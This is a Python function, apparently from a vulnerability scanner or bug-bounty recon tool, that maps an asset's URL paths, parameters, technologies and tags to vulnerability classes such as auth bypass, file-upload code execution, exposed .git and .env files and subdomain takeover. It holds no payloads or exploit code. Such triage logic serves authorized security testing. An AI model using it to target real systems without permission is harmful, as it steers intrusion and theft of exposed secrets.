def get_vulns_for_asset(url: str, params: List[str], tech: List[str], tags: List[str]) -> List[VulnPattern]:
    """
    Given an asset's properties, return matched VulnPatterns from knowledge base.
    This is the core ML-free matching engine.
    """
    matched_ids: set = set()
    url_lower = url.lower()

    # Path matching
    for path_fragment, vuln_ids in PATH_VULN_MAP:
        if path_fragment in url_lower:
            matched_ids.update(vuln_ids)

    # Parameter matching
    for param in params:
        param_lower = param.lower()
        for mapped_param, vuln_ids in PARAM_VULN_MAP.items():
            if param_lower == mapped_param or param_lower.endswith(f"_{mapped_param}") or mapped_param in param_lower:
                matched_ids.update(vuln_ids)

    # Tech matching
    for t in tech:
        matched_ids.update(TECH_VULN_MAP.get(t, []))

    # Tag matching
    for tag in tags:
        if "admin" in tag:     matched_ids.add("auth_bypass_403")
        if "upload" in tag:    matched_ids.add("rce_file_upload")
        if "graphql" in tag:   matched_ids.add("info_graphql_introspection")
        if "actuator" in tag:  matched_ids.add("info_spring_actuator")
        if "git" in tag:       matched_ids.add("info_git_exposure")
        if "env" in tag:       matched_ids.add("info_env_file")
        if "swagger" in tag:   matched_ids.add("info_swagger")
        if "oauth" in tag:     matched_ids.add("auth_oauth_redirect")
        if "cors" in tag:      matched_ids.add("cors_misconfiguration")
        if "takeover" in tag:  matched_ids.add("subdomain_takeover")

    return [VULN_PATTERNS[vid] for vid in matched_ids if vid in VULN_PATTERNS]
